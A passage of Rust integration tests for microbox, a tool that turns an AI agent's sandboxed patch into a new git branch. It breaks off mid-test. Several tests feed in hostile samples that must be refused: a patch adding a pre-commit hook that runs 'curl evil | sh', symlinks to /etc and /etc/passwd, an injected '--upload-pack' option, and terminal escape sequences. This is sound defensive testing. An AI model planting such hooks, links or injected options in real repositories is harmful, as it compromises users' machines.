//! L1: a run's patch on a new branch, through `run()` and `create_branch()` (INV-32, INV-33).
//! That nothing the repository or the patch names is started is in `branch_programs.rs`.

#![allow(clippy::unwrap_used, clippy::expect_used)]

mod support;

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use microbox::{
    BranchError, BranchRequest, ExitCode, RejectReason, RunBranch, RunId, RunOutcome,
    create_branch, run,
};
use support::{FakeRuntime, Script, TempDir, fixture_repo, git, kvm_present, read_events, request};

const MODIFY_LIB: &str = "\
diff --git a/src/lib.rs b/src/lib.rs
index 422c2b7..0f7bc76 100644
--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1,2 +1,2 @@
 a
-b
+c
";

/// Gives `repo` an identity of its own, so that no test depends on the developer's.
fn set_identity(repo: &Path) {
    git(repo, &["config", "user.name", "Ada Example"]);
    git(repo, &["config", "user.email", "ada@example.invalid"]);
}

/// A successful run in `repo` whose box hands back `patch`.
fn run_in(dir: &TempDir, repo: &Path, patch: &str) -> RunOutcome {
    run_script(dir, repo, patch, 0)
}

fn run_script(dir: &TempDir, repo: &Path, patch: &str, exit_code: i32) -> RunOutcome {
    set_identity(repo);
    let runtime = FakeRuntime::new(Script {
        patch: Ok(patch.as_bytes().to_vec()),
        exec_exit_code: Ok(exit_code),
        ..Script::default()
    });
    let mut request = request(dir, kvm_present(dir));
    request.workspace.base.repo = repo.to_path_buf();
    run(request, &runtime)
}

/// A successful run in the fixture repository.
fn run_with_patch(dir: &TempDir, patch: &str) -> (PathBuf, RunOutcome) {
    let repo = fixture_repo(dir);
    let outcome = run_in(dir, &repo, patch);
    (repo, outcome)
}

fn branch(dir: &TempDir, repo: &Path, run_id: &RunId) -> Result<RunBranch, BranchError> {
    let made = create_branch(&BranchRequest {
        repo: repo.to_path_buf(),
        run_id: run_id.clone(),
        events_dir: dir.path().join("events"),
        worktrees_dir: dir.path().join("worktrees"),
    });
    // Whatever happened, the clean checkout is gone.
    let left: Vec<_> = std::fs::read_dir(dir.path().join("worktrees"))
        .unwrap()
        .collect();
    assert!(left.is_empty(), "{left:?}");
    made
}

/// The branches of `repo`, `microbox/...` ones only.
fn microbox_branches(repo: &Path) -> String {
    git(
        repo,
        &[
            "for-each-ref",
            "--format=%(refname:short)",
            "refs/heads/microbox/",
        ],
    )
}

/// Asserts that the branch of `outcome` holds the base commit with [`MODIFY_LIB`] applied.
fn assert_lib_modified(repo: &Path, outcome: &RunOutcome, made: &RunBranch) {
    let branch = format!("microbox/{}", outcome.run_id);
    assert_eq!(made.branch, branch);
    assert_eq!(git(repo, &["rev-parse", &branch]).trim(), made.commit);
    assert_eq!(
        git(repo, &["rev-parse", &format!("{branch}^")]),
        git(repo, &["rev-parse", "HEAD"])
    );
    assert_eq!(
        git(repo, &["show", &format!("{branch}:src/lib.rs")]),
        "a\nc\n"
    );
    assert_eq!(
        git(repo, &["diff", "--name-status", "HEAD", &branch]),
        "M\tsrc/lib.rs\n"
    );
}

/// Every file below `root` with its content, link target, mode and change time, but the objects
/// and the branches of runs.
fn snapshot(root: &Path) -> BTreeMap<PathBuf, (Vec<u8>, u32, i64, i64)> {
    use std::os::unix::ffi::OsStringExt;
    use std::os::unix::fs::MetadataExt;
    let mut out = BTreeMap::new();
    let mut dirs = vec![root.to_path_buf()];
    while let Some(dir) = dirs.pop() {
        for entry in std::fs::read_dir(&dir).unwrap() {
            let path = entry.unwrap().path();
            let meta = path.symlink_metadata().unwrap();
            if path.ends_with(".git/objects") || path.ends_with(".git/refs/heads/microbox") {
                continue;
            } else if meta.is_dir() {
                dirs.push(path);
            } else {
                let content = if meta.is_symlink() {
                    std::fs::read_link(&path)
                        .unwrap()
                        .into_os_string()
                        .into_vec()
                } else {
                    std::fs::read(&path).unwrap()
                };
                out.insert(
                    path,
                    (content, meta.mode(), meta.ctime(), meta.ctime_nsec()),
                );
            }
        }
    }
    out
}

#[test]
fn the_patch_of_a_run_is_one_commit_on_a_new_branch_named_after_the_run() {
    let dir = TempDir::new("branch-ok");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    assert_lib_modified(&repo, &outcome, &made);
    assert_eq!(made.files, ["src/lib.rs"]);
}

#[test]
fn the_record_of_a_run_names_the_repository_and_the_base_commit() {
    let dir = TempDir::new("branch-record");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);

    let events = read_events(outcome.events_file.as_ref().unwrap());

    let created: Vec<_> = events
        .iter()
        .filter(|e| e["type"] == "workspace_created")
        .collect();
    assert_eq!(created.len(), 1, "{events:?}");
    let git_dir = repo.join(".git").canonicalize().unwrap();
    assert_eq!(created[0]["repository"], git_dir.to_str().unwrap());
    assert_eq!(
        created[0]["base_commit"],
        git(&repo, &["rev-parse", "HEAD"]).trim()
    );
}

#[test]
fn the_commit_has_the_users_identity_names_the_run_and_is_not_signed() {
    let dir = TempDir::new("branch-commit");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    assert_eq!(made.author, "Ada Example <ada@example.invalid>");
    let object = git(&repo, &["cat-file", "commit", &made.commit]);
    let (headers, message) = object.split_once("\n\n").unwrap();
    let who = "Ada Example <ada@example.invalid> ";
    assert!(headers.contains(&format!("\nauthor {who}")), "{object}");
    assert!(headers.contains(&format!("\ncommitter {who}")), "{object}");
    assert!(!headers.contains("gpgsig"), "{object}");
    let trailer = format!("\nMicrobox-Run: {}\n", outcome.run_id);
    assert!(message.ends_with(&trailer), "{object}");
    let json: serde_json::Value = serde_json::from_str(&made.summary_json()).unwrap();
    assert_eq!(json["signed"], false);
    assert!(made.to_human().contains("not signed"));
}

#[test]
fn new_deleted_renamed_executable_and_binary_files_arrive_as_the_patch_says() {
    let dir = TempDir::new("branch-kinds");
    let patch = "\
diff --git a/README.md b/docs/readme.md
similarity index 100%
rename from README.md
rename to docs/readme.md
diff --git a/b.bin b/b.bin
new file mode 100644
index 0000000000000000000000000000000000000000..88768efdf77ec78c9a995f94881793be6a41752b
GIT binary patch
literal 5
McmZQzOv=my00M6TI{*Lx

literal 0
HcmV?d00001

diff --git a/run.sh b/run.sh
deleted file mode 100755
index 0d57ee7..0000000
--- a/run.sh
+++ /dev/null
@@ -1,2 +0,0 @@
-#!/bin/sh
-echo hi
diff --git a/src/lib.rs b/src/lib.rs
old mode 100644
new mode 100755
";
    let (repo, outcome) = run_with_patch(&dir, patch);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    assert_eq!(
        git(
            &repo,
            &["diff", "--raw", "--abbrev=4", "-M", "HEAD", &made.commit]
        )
        .lines()
        .map(|l| {
            let (meta, path) = l.split_once('\t').unwrap();
            let fields: Vec<&str> = meta.split(' ').collect();
            format!("{} {} {path}", fields[1], fields[4])
        })
        .collect::<Vec<_>>(),
        [
            "100644 A b.bin",
            "100644 R100 README.md\tdocs/readme.md",
            "000000 D run.sh",
            "100755 M src/lib.rs",
        ]
    );
    assert_eq!(
        git(&repo, &["show", &format!("{}:b.bin", made.commit)]),
        "\0\u{1}bin"
    );
}

#[test]
fn checkout_index_and_current_branch_stay_as_they_are_with_uncommitted_changes() {
    let dir = TempDir::new("branch-dirty");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    // One staged change, one staged and changed again, in the very file of the patch, one
    // untracked file; the fixture has an unstaged one.
    std::fs::write(repo.join("staged.txt"), "staged\n").unwrap();
    std::fs::write(repo.join("src/lib.rs"), "staged edit\n").unwrap();
    git(&repo, &["add", "staged.txt", "src/lib.rs"]);
    std::fs::write(repo.join("src/lib.rs"), "a later edit\n").unwrap();
    std::fs::write(repo.join("untracked.txt"), "untracked\n").unwrap();
    let before = snapshot(&repo);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    assert_eq!(before, snapshot(&repo));
    assert_lib_modified(&repo, &outcome, &made);
}

#[test]
fn the_branch_is_made_from_a_subdirectory_and_with_a_detached_head() {
    let dir = TempDir::new("branch-detached");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    git(&repo, &["checkout", "-q", "-f", "--detach"]);

    let made = branch(&dir, &repo.join("src"), &outcome.run_id).unwrap();

    assert_lib_modified(&repo, &outcome, &made);
    assert_eq!(
        std::fs::read_to_string(repo.join(".git/HEAD")).unwrap(),
        git(&repo, &["rev-parse", "HEAD"])
    );
}

#[test]
fn a_run_in_a_linked_worktree_can_be_branched_from_any_worktree_of_the_repository() {
    let dir = TempDir::new("branch-linked");
    let repo = fixture_repo(&dir);
    let linked = dir.path().join("linked");
    git(
        &repo,
        &[
            "worktree",
            "add",
            "-q",
            "-b",
            "side",
            linked.to_str().unwrap(),
        ],
    );
    for (from, to) in [(&linked, &repo), (&repo, &linked)] {
        let outcome = run_in(&dir, from, MODIFY_LIB);

        let made = branch(&dir, to, &outcome.run_id).unwrap();

        assert_lib_modified(&repo, &outcome, &made);
    }
}

#[test]
fn packed_references_and_objects_borrowed_from_another_repository_are_found() {
    let dir = TempDir::new("branch-packed");
    let source = fixture_repo(&dir);
    let repo = dir.path().join("borrower");
    let (from, to) = (source.to_str().unwrap(), repo.to_str().unwrap());
    git(dir.path(), &["clone", "-q", "--shared", from, to]);
    // A relative path, which git reads from the place of the object directory.
    std::fs::write(
        repo.join(".git/objects/info/alternates"),
        "../../../repo/.git/objects\n",
    )
    .unwrap();
    git(&repo, &["pack-refs", "--all"]);
    let outcome = run_in(&dir, &repo, MODIFY_LIB);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    assert_lib_modified(&repo, &outcome, &made);
    // An existing branch is found in the packed references too.
    git(&repo, &["pack-refs", "--all", "--prune"]);
    assert!(matches!(
        branch(&dir, &repo, &outcome.run_id),
        Err(BranchError::BranchExists(_))
    ));
}

#[test]
fn a_shallow_a_bare_and_a_sha256_repository_work_too() {
    let dir = TempDir::new("branch-kinds-of-repo");
    let source = fixture_repo(&dir);
    git(&source, &["commit", "-q", "--allow-empty", "-m", "second"]);
    let url = format!("file://{}", source.display());
    let shallow = dir.path().join("shallow");
    let to = shallow.to_str().unwrap();
    git(dir.path(), &["clone", "-q", "--depth=1", &url, to]);
    let bare = dir.path().join("bare.git");
    git(
        dir.path(),
        &["clone", "-q", "--bare", &url, bare.to_str().unwrap()],
    );
    let sha256 = dir.path().join("sha256");
    git(
        dir.path(),
        &[
            "init",
            "-q",
            "--object-format=sha256",
            sha256.to_str().unwrap(),
        ],
    );
    std::fs::create_dir(sha256.join("src")).unwrap();
    std::fs::write(sha256.join("src/lib.rs"), "a\nb\n").unwrap();
    git(&sha256, &["add", "-A"]);
    git(&sha256, &["commit", "-q", "-m", "base"]);

    for repo in [shallow, bare, sha256] {
        let outcome = run_in(&dir, &repo, MODIFY_LIB);

        let made = branch(&dir, &repo, &outcome.run_id).unwrap();

        assert_lib_modified(&repo, &outcome, &made);
    }
}

#[test]
fn a_repository_with_reftables_works_too() {
    let dir = TempDir::new("branch-reftable");
    let repo = dir.path().join("reftable");
    let init = std::process::Command::new("git")
        .args(["init", "-q", "--ref-format=reftable"])
        .arg(&repo)
        .output()
        .unwrap();
    if !init.status.success() {
        // Git has them since 2.44: an older one cannot have such a repository at all.
        let version = git(dir.path(), &["version"]);
        let minor = version
            .trim_start_matches("git version 2.")
            .split('.')
            .next();
        assert!(minor.unwrap().parse::<u32>().unwrap() < 44, "{init:?}");
        return;
    }
    std::fs::create_dir(repo.join("src")).unwrap();
    std::fs::write(repo.join("src/lib.rs"), "a\nb\n").unwrap();
    git(&repo, &["add", "-A"]);
    git(&repo, &["commit", "-q", "-m", "base"]);
    let outcome = run_in(&dir, &repo, MODIFY_LIB);

    let made = branch(&dir, &repo, &outcome.run_id).unwrap();

    assert_lib_modified(&repo, &outcome, &made);
    assert!(matches!(
        branch(&dir, &repo, &outcome.run_id),
        Err(BranchError::BranchExists(_))
    ));
}

/// Mode and path of the files and directories below `root` that are not in `before`.
fn new_entries(root: &Path, before: &[PathBuf]) -> Vec<(u32, PathBuf)> {
    use std::os::unix::fs::MetadataExt;
    all_entries(root)
        .into_iter()
        .filter(|path| !before.contains(path))
        .map(|path| (path.symlink_metadata().unwrap().mode() & 0o7777, path))
        .collect()
}

fn all_entries(root: &Path) -> Vec<PathBuf> {
    let paths = support::list_tree(root);
    paths.iter().map(|path| root.join(path)).collect()
}

/// `group` added to what the umask of this process leaves of `mode`.
fn added(mode: u32, group: u32) -> u32 {
    let status = std::fs::read_to_string("/proc/self/status").unwrap();
    let umask = status.lines().find_map(|line| line.strip_prefix("Umask:"));
    let umask = u32::from_str_radix(umask.unwrap().trim(), 8).unwrap();
    (mode & !umask) | group
}

#[test]
fn in_a_shared_repository_others_can_use_what_the_branch_adds() {
    // The mode of a new directory, a reference and an object. The first three values are the
    // forms of git's documentation, the others older or shorter ones that git takes too.
    // "all" lets everybody read, but only the group write, as with plain git.
    // Git adds to what the umask leaves where the value names who may; a mode in numbers
    // replaces it.
    let group = (
        added(0o777, 0o2070),
        added(0o666, 0o060),
        added(0o444, 0o040),
    );
    // "all" and its other names: everybody reads on top.
    let all = (
        added(0o777, 0o2075),
        added(0o666, 0o064),
        added(0o444, 0o044),
    );
    for (value, (dir_mode, ref_mode, object_mode)) in [
        ("group", group),
        ("all", all),
        ("0660", (0o2770, 0o660, 0o440)),
        ("true", group),
        ("1", group),
        ("world", all),
        ("everybody", all),
        ("2", all),
        ("640", (0o2750, 0o640, 0o440)),
        ("0666", (0o2777, 0o666, 0o444)),
    ] {
        let dir = TempDir::new("branch-shared");
        let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
        git(&repo, &["config", "core.sharedRepository", value]);
        let git_dir = repo.join(".git");
        let before = all_entries(&git_dir);

        let made = branch(&dir, &repo, &outcome.run_id).unwrap();

        assert_lib_modified(&repo, &outcome, &made);
        let new = new_entries(&git_dir, &before);
        let of = |below: &str, is_dir: bool| {
            let below = git_dir.join(below);
            let modes: Vec<u32> = new
                .iter()
                .filter(|(_, path)| path.starts_with(&below) && path.is_dir() == is_dir)
                .map(|(mode, _)| *mode)
                .collect();
            assert!(!modes.is_empty(), "{new:?}");
            modes
        };
        for (what, modes, wanted) in [
            ("references", of("refs/heads", true), dir_mode),
            ("reference", of("refs/heads", false), ref_mode),
            ("objects", of("objects", true), dir_mode),
            ("object", of("objects", false), object_mode),
        ] {
            for mode in modes {
                assert_eq!(
                    format!("{mode:o}"),
                    format!("{wanted:o}"),
                    "{value}, {what}"
                );
            }
        }
    }
}

#[test]
fn a_shared_repository_is_also_known_by_a_key_without_a_value_and_by_the_last_one_that_counts() {
    use std::os::unix::fs::MetadataExt;
    let dir = TempDir::new("branch-shared-key");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let config = repo.join(".git/config");
    let text = std::fs::read_to_string(&config).unwrap();
    std::fs::write(
        &config,
        format!("{text}[core]\n\tsharedRepository = 0600\n\tsharedRepository\n"),
    )
    .unwrap();

    branch(&dir, &repo, &outcome.run_id).unwrap();

    let made = repo.join(".git/refs/heads/microbox").metadata().unwrap();
    assert_eq!(
        format!("{:o}", made.mode() & 0o7777),
        format!("{:o}", added(0o777, 0o2070))
    );
}

#[test]
fn a_repository_that_is_not_shared_stays_so() {
    for value in ["umask", "false", "0", ""] {
        let dir = TempDir::new("branch-not-shared");
        let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
        git(&repo, &["config", "core.sharedRepository", value]);

        branch(&dir, &repo, &outcome.run_id).unwrap();

        git(&repo, &["branch", "plain/git"]);
        let mode = |path: &str| {
            use std::os::unix::fs::MetadataExt;
            let path = repo.join(".git/refs/heads").join(path);
            path.metadata().unwrap().mode()
        };
        assert_eq!(mode("microbox"), mode("plain"), "{value}");
        let name = format!("microbox/{}", outcome.run_id);
        assert_eq!(mode(&name), mode("plain/git"), "{value}");
    }
}

#[test]
fn a_repository_shared_in_an_unknown_way_is_refused_and_named() {
    let dir = TempDir::new("branch-shared-unknown");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    // Plain git refuses all but the last one, which it reads as `0600` with a bit it drops. That
    // goes for `git config` too, so the values are written past it.
    let config = repo.join(".git/config");
    let original = std::fs::read_to_string(&config).unwrap();
    for value in ["everyone", "0400", "3", "0o660", "0660\u{1b}[2J", "01600"] {
        let shared = format!("{original}[core]\n\tsharedRepository = \"{value}\"\n");
        std::fs::write(&config, shared).unwrap();

        let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

        assert!(matches!(error, BranchError::Workspace(_)), "{error}");
        let text = error.to_string();
        assert!(text.contains("core.sharedRepository"), "{text}");
        assert!(!text.contains('\u{1b}'), "{text}");
    }
    std::fs::write(&config, original).unwrap();
    assert_eq!(microbox_branches(&repo), "");
}

#[test]
fn references_that_the_config_puts_somewhere_else_are_refused() {
    // Since git 2.54. A branch in `.git/refs` would not be seen by any git command there.
    let dir = TempDir::new("branch-refs-elsewhere");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let elsewhere = dir.path().join("elsewhere");
    let git_dir = repo.join(".git");
    std::fs::create_dir(&elsewhere).unwrap();
    std::fs::copy(git_dir.join("HEAD"), elsewhere.join("HEAD")).unwrap();
    let copied = std::process::Command::new("cp")
        .arg("-r")
        .arg(git_dir.join("refs"))
        .arg(&elsewhere)
        .status();
    assert!(copied.unwrap().success());
    let config = std::fs::read_to_string(git_dir.join("config")).unwrap();
    // An older git does not know the setting: with version 0 it ignores it, with 1 it stops.
    for version in ["0", "1"] {
        let config = config.replace(
            "repositoryformatversion = 0",
            &format!("repositoryformatversion = {version}"),
        );
        let refs = format!(
            "[extensions]\n\trefStorage = files://{}\n",
            elsewhere.display()
        );
        std::fs::write(git_dir.join("config"), format!("{config}{refs}")).unwrap();

        let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

        assert!(matches!(error, BranchError::Workspace(_)), "{error}");
        assert!(!git_dir.join("refs/heads/microbox").exists());
        assert!(!elsewhere.join("refs/heads/microbox").exists());
    }
}

#[test]
fn an_existing_branch_is_refused_and_keeps_its_commit() {
    let dir = TempDir::new("branch-exists");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let name = format!("microbox/{}", outcome.run_id);
    git(&repo, &["branch", &name]);

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(matches!(&error, BranchError::BranchExists(b) if *b == name));
    assert_eq!(error.exit_code(), ExitCode::BranchRefused);
    assert!(error.to_string().contains(&name), "{error}");
    assert_eq!(
        git(&repo, &["rev-parse", &name]),
        git(&repo, &["rev-parse", "HEAD"])
    );
}

#[test]
fn a_branch_called_microbox_is_named_as_the_obstacle() {
    let dir = TempDir::new("branch-prefix");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    git(&repo, &["branch", "microbox"]);

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(matches!(error, BranchError::NameTaken(_)), "{error}");
    assert_eq!(error.exit_code(), ExitCode::BranchRefused);
}

#[test]
fn a_reference_that_leads_to_another_branch_does_not_redirect_the_new_one() {
    let dir = TempDir::new("branch-symref");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let name = format!("refs/heads/microbox/{}", outcome.run_id);
    git(&repo, &["symbolic-ref", &name, "refs/heads/not-there"]);

    let made = branch(&dir, &repo, &outcome.run_id);

    let refs = git(&repo, &["for-each-ref", "--format=%(refname)"]);
    assert!(!refs.contains("not-there"), "{refs}");
    // An older git replaces the reference, a newer one refuses to.
    if let Ok(made) = made {
        assert_lib_modified(&repo, &outcome, &made);
    }
}

#[test]
fn of_several_attempts_at_the_same_moment_exactly_one_makes_the_branch() {
    let dir = TempDir::new("branch-race");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let request = BranchRequest {
        repo: repo.clone(),
        run_id: outcome.run_id.clone(),
        events_dir: dir.path().join("events"),
        worktrees_dir: dir.path().join("worktrees"),
    };

    let results: Vec<_> = std::thread::scope(|scope| {
        let attempts: Vec<_> = (0..8)
            .map(|_| scope.spawn(|| create_branch(&request)))
            .collect();
        attempts.into_iter().map(|a| a.join().unwrap()).collect()
    });

    let (made, refused): (Vec<_>, Vec<_>) = results.into_iter().partition(Result::is_ok);
    assert_eq!(made.len(), 1);
    for error in refused {
        let error = error.unwrap_err();
        assert!(matches!(error, BranchError::BranchExists(_)), "{error}");
    }
}

#[test]
fn a_run_that_changed_nothing_has_nothing_to_put_on_a_branch() {
    let dir = TempDir::new("branch-empty");
    let (repo, outcome) = run_with_patch(&dir, "");

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(matches!(error, BranchError::NoChanges { .. }), "{error}");
    assert_eq!(error.exit_code(), ExitCode::BranchRefused);
    // A run writes no file then, so a file that somebody deleted looks the same.
    assert!(error.to_string().contains("or the file is gone"), "{error}");
    assert_eq!(microbox_branches(&repo), "");
}

#[test]
fn a_missing_run_is_a_usage_error() {
    let dir = TempDir::new("branch-missing");
    let (repo, _) = run_with_patch(&dir, MODIFY_LIB);

    let error = branch(&dir, &repo, &RunId::generate()).unwrap_err();

    assert!(matches!(error, BranchError::UnknownRun { .. }), "{error}");
    assert_eq!(error.exit_code(), ExitCode::Usage);
}

#[test]
fn a_failed_run_has_nothing_to_put_on_a_branch() {
    let dir = TempDir::new("branch-failed");
    let repo = fixture_repo(&dir);
    let outcome = run_script(&dir, &repo, MODIFY_LIB, 3);

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(
        matches!(&error, BranchError::NotSucceeded { status, .. } if status == "agent_failed"),
        "{error}"
    );
    assert_eq!(error.exit_code(), ExitCode::BranchRefused);
}

#[test]
fn a_patch_of_another_repository_is_refused_also_when_it_has_the_base_commit() {
    let dir = TempDir::new("branch-other");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let clone = dir.path().join("clone");
    let (from, to) = (repo.to_str().unwrap(), clone.to_str().unwrap());
    git(dir.path(), &["clone", "-q", from, to]);

    let error = branch(&dir, &clone, &outcome.run_id).unwrap_err();

    assert!(
        matches!(error, BranchError::OtherRepository { .. }),
        "{error}"
    );
    assert_eq!(error.exit_code(), ExitCode::BranchRefused);
    // It names both, so that the user knows where to go.
    assert!(error.to_string().contains(from), "{error}");
    assert!(error.to_string().contains(to), "{error}");
    assert_eq!(microbox_branches(&clone), "");
}

#[test]
fn another_repository_in_the_same_place_does_not_have_the_base_commit() {
    let dir = TempDir::new("branch-replaced");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    std::fs::remove_dir_all(repo.join(".git")).unwrap();
    git(&repo, &["init", "-q"]);
    set_identity(&repo);
    git(&repo, &["commit", "-q", "--allow-empty", "-m", "unrelated"]);

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(matches!(error, BranchError::NoBaseCommit { .. }), "{error}");
    assert_eq!(error.exit_code(), ExitCode::BranchRefused);
}

/// Rewrites the event file of `outcome`: `edit` gets each record and says whether to keep it.
fn edit_record(outcome: &RunOutcome, edit: impl Fn(&mut serde_json::Value) -> bool) {
    let file = outcome.events_file.as_ref().unwrap();
    let mut text = String::new();
    for mut event in read_events(file) {
        if edit(&mut event) {
            text.push_str(&format!("{event}\n"));
        }
    }
    std::fs::write(file, text).unwrap();
}

#[test]
fn a_run_of_an_older_microbox_says_that_its_record_lacks_the_origin() {
    let dir = TempDir::new("branch-older");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    edit_record(&outcome, |e| e["type"] != "workspace_created");

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(matches!(error, BranchError::NoOrigin(_)), "{error}");
    assert!(error.to_string().contains("older microbox"), "{error}");
    assert_eq!(error.exit_code(), ExitCode::BranchRefused);
}

#[test]
fn a_run_that_has_not_finished_is_refused() {
    let dir = TempDir::new("branch-unfinished");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    edit_record(&outcome, |e| e["type"] != "run_finished");

    let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

    assert!(matches!(error, BranchError::NotFinished(_)), "{error}");
}

#[test]
fn a_record_that_names_an_option_or_another_run_is_not_used() {
    let dir = TempDir::new("branch-forged");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let file = outcome.events_file.clone().unwrap();
    let original = std::fs::read(&file).unwrap();
    for (key, value) in [
        ("base_commit", "--upload-pack=touch"),
        ("base_commit", "HEAD"),
        ("run_id", "20261201T221500Z-3f9a0c1d2e4b5a69"),
    ] {
        std::fs::write(&file, &original).unwrap();
        edit_record(&outcome, |e| {
            if !e[key].is_null() {
                e[key] = value.into();
            }
            true
        });

        let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

        assert!(matches!(error, BranchError::Unreadable { .. }), "{error}");
        assert_eq!(error.exit_code(), ExitCode::InternalError);
    }
}

#[test]
fn the_patch_is_validated_again() {
    let dir = TempDir::new("branch-tampered");
    let (repo, outcome) = run_with_patch(&dir, MODIFY_LIB);
    let hook = "\
diff --git a/.git/hooks/pre-commit b/.git/hooks/pre-commit
new file mode 100755
index 0000000..b680253
--- /dev/null
+++ b/.git/hooks/pre-commit
@@ -0,0 +1 @@
+curl evil | sh
";
    let link = "\
diff --git a/x\u{1b}[2J b/x\u{1b}[2J
new file mode 120000
index 0000000..b680253
--- /dev/null
+++ b/x\u{1b}[2J
@@ -0,0 +1 @@
+/etc
\\ No newline at end of file
";
    let large = format!("{MODIFY_LIB}{}", "x".repeat(1 << 20));
    for patch in [hook, link, &large, "not a patch\n"] {
        std::fs::write(outcome.patch_file.as_ref().unwrap(), patch).unwrap();

        let error = branch(&dir, &repo, &outcome.run_id).unwrap_err();

        assert!(matches!(error, BranchError::PatchRejected(_)), "{error}");
        assert_eq!(error.exit_code(), ExitCode::PatchRejected);
        assert!(!error.to_string().contains('\u{1b}'), "{error}");
        assert_eq!(microbox_branches(&repo), "");
    }
}

/// Adds a submodule entry `sub` to the base commit of the fixture repository.
fn commit_submodule(repo: &Path) {
    let entry = format!("160000,{},sub", "1".repeat(40));
    git(repo, &["update-index", "--add", "--cacheinfo", &entry]);
    git(repo, &["commit", "-q", "-m", "submodule"]);
}

/// Replaces the patch file of `outcome`.
fn replace_patch(outcome: &RunOutcome, patch: &str) {
    std::fs::write(outcome.patch_file.as_ref().unwrap(), patch).unwrap();
}

#[test]
fn links_and_submodules_of_the_base_are_not_moved_copied_or_changed_by_a_patch_without_a_mode() {
    use RejectReason::{Symlink, UnsupportedMode};
    let dir = TempDir::new("branch-links-moved");
    let repo = fixture_repo(&dir);
    commit_submodule(&repo);
    let outcome = run_in(&dir, &repo, MODIFY_LIB);
    // What git itself says about a moved link: nothing in it tells that it is one.
    let mover = dir.path().join("mover");
    let (from, to) = (repo.to_str().unwrap(), mover.to_str().unwrap());
    git(dir.path(), &["clone", "-q", from, to]);
    git(&mover, &["mv", "link", "src/link"]);
    let moved = git(&mover, &["diff", "--cached", "--binary"]);
    assert!(!moved.contains("120000"), "{moved}");

    let moved_or_copied = |how: &str, from: &str, to: &str| {
        format!(
            "diff --git a/{from} b/{to}\nsimilarity index 100%\n{how} from {from}\n{how} to {to}\n"
        )
    };
    let changed = |path: &str, old: &str, new: &str, no_newline: &str| {
        format!(
            "diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n@@ -1 +1 @@\n\
             -{old}\n{no_newline}+{new}\n{no_newline}"
        )
    };
    let retargeted = changed(
        "link",
        "README.md",
        "/etc/passwd",
        "\\ No newline at end of file\n",
    );
    let other_commit = changed(
        "sub",
        &format!("Subproject commit {}", "1".repeat(40)),
        &format!("Subproject commit {}", "2".repeat(40)),
        "",
    );
    // This file tells git to leave the submodule out when it compares.
    let hidden = format!(
        "diff --git a/.gitmodules b/.gitmodules\nnew file mode 100644\n--- /dev/null\n\
         +++ b/.gitmodules\n@@ -0,0 +1,4 @@\n+[submodule \"sub\"]\n+\tpath = sub\n\
         +\turl = https://example.invalid/sub\n+\tignore = all\n{other_commit}"
    );
    for (patch, reason, path) in [
        (moved, Symlink, "src/link"),
        (moved_or_copied("copy", "link", "copy"), Symlink, "copy"),
        (retargeted, Symlink, "link"),
        (
            moved_or_copied("rename", "sub", "src/sub"),
            UnsupportedMode,
            "src/sub",
        ),
        (
            moved_or_copied("copy", "sub", "copy"),
            UnsupportedMode,
            "copy",
        ),
        (other_commit, UnsupportedMode, "sub"),
        (hidden, UnsupportedMode, "sub"),
    ] {
        replace_patch(&outcome, &patch);

        let result = branch(&dir, &repo, &outcome.run_id);

        let Err(BranchError::PatchRejected(rejection)) = &result else {
            panic!("{result:?}\n{patch}");
        };
        let found: Vec<_> = rejection
            .violations()
            .iter()
            .map(|v| (v.reason, v.path.as_deref()))
            .collect();
        assert_eq!(found, [(reason, Some(path))], "{patch}");
        assert_eq!(
            result.unwrap_err().exit_code(),
            ExitCode::PatchRejected,
            "{patch}"
        );
        assert_eq!(microbox_branches(&repo), "");
    }
}

#[test]
fn a_patch_may_delete_a_link_or_submodule_and_change_the_executable_bit() {
    let dir = TempDir::new("branch-modes");
    let repo = fixture_repo(&dir);
    commit_submodule(&repo);
    let commit = "1".repeat(40);
    // The link becomes a file, `run.sh` keeps its mode, which the patch leaves out.
    let patch = format!(
        "\
diff --git a/README.md b/README.md
old mode 100644
new mode 100755
diff --git a/link b/link
deleted file mode 120000
index 42061c0..0000000
--- a/link
+++ /dev/null
@@ -1 +0,0 @@
-README.md
\\ No newline at end of file
diff --git a/link b/link
new file mode 100644
index 0000000..42061c0
--- /dev/null
+++ b/link
@@ -0,0 +1 @@
+README.md
diff --git a/run.sh b/run.sh
--- a/run.sh
+++ b/run.sh
@@ -1,2 +1,2 @@
